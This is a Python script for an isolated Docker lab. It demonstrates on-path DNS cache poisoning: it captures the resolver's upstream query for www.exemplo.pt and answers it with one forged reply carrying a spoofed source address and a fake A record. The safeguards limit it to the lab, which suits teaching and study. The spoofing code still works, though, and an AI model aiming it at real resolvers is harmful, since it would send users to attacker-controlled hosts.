#!/usr/bin/env python3
"""One-response, on-path DNS demonstration for the isolated Docker lab (Linux)."""
import argparse
import socket
import struct
import time

RESOLVER = "172.28.0.20"
AUTH = "172.28.0.30"
NAME = b"\x03www\x07exemplo\x02pt\x00"
FAKE = "172.28.0.40"


def checksum(data):
    if len(data) % 2:
        data += b"\x00"
    total = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    while total >> 16:
        total = (total & 65535) + (total >> 16)
    return (~total) & 65535


def forge_reply(frame):
    """Return an IPv4 reply only for the lab's exact, outbound IN/A question."""
    if len(frame) < 42 or frame[12:14] != b"\x08\x00":
        return None
    ip = frame[14:]
    ihl = (ip[0] & 15) * 4
    if ip[0] >> 4 != 4 or ihl < 20 or len(ip) < ihl + 8:
        return None
    total = struct.unpack("!H", ip[2:4])[0]
    if total > len(ip) or total < ihl + 8:
        return None
    if ip[9] != 17 or struct.unpack("!H", ip[6:8])[0] & 0x3fff:
        return None
    if ip[12:16] != socket.inet_aton(RESOLVER) or ip[16:20] != socket.inet_aton(AUTH):
        return None
    udp = ip[ihl:total]
    sport, dport, length, _ = struct.unpack("!HHHH", udp[:8])
    if dport != 53 or sport == 0 or length != len(udp):
        return None
    query = udp[8:]
    if len(query) < 12:
        return None
    txid, flags, qd, an, ns, ar = struct.unpack("!6H", query[:12])
    question = NAME + struct.pack("!HH", 1, 1)
    if flags & 0xf800 or (qd, an, ns) != (1, 0, 0):
        return None
    if query[12:12 + len(question)] != question:
        return None
    # The demo resolver disables cookies. Ignore its EDNS OPT; an ordinary
    # non-EDNS answer is valid. Never copy AD/CD into an unsigned answer.
    dns = struct.pack("!6H", txid, 0x8480 | (flags & 0x0100), 1, 1, 0, 0)
    dns += question + b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 60, 4)
    dns += socket.inet_aton(FAKE)
    udp_reply = struct.pack("!HHHH", 53, sport, len(dns) + 8, 0) + dns
    header = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(udp_reply),
                         txid, 0, 64, 17, 0, socket.inet_aton(AUTH),
                         socket.inet_aton(RESOLVER))
    header = header[:10] + struct.pack("!H", checksum(header)) + header[12:]
    return header + udp_reply


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--timeout", type=float, default=60,
                        help="Maximum seconds to wait for one lab query (1-300)")
    args = parser.parse_args()
    if not 1 <= args.timeout <= 300:
        parser.error("timeout must be between 1 and 300 seconds")
    if not hasattr(socket, "AF_PACKET"):
        parser.error("Run inside the Linux demo container, not on the host")
    with socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003)) as capture, \
         socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW) as sender:
        capture.bind(("eth0", 0))
        capture.settimeout(1)
        sender.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        deadline = time.monotonic() + args.timeout
        print("READY: waiting for www.exemplo.pt IN A; one forged reply only", flush=True)
        while time.monotonic() < deadline:
            try:
                frame = capture.recv(65535)
            except socket.timeout:
                continue
            reply = forge_reply(frame)
            if reply is None:
                continue
            sender.sendto(reply, (RESOLVER, 0))
            port = struct.unpack("!H", reply[22:24])[0]
            print(f"SENT: {AUTH}:53 -> {RESOLVER}:{port}, A={FAKE}, TTL=60. "
                  "Verify the client answer and a second cached query.", flush=True)
            return 0
    print("TIMEOUT: no matching upstream query; check cache and lab configuration.", flush=True)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
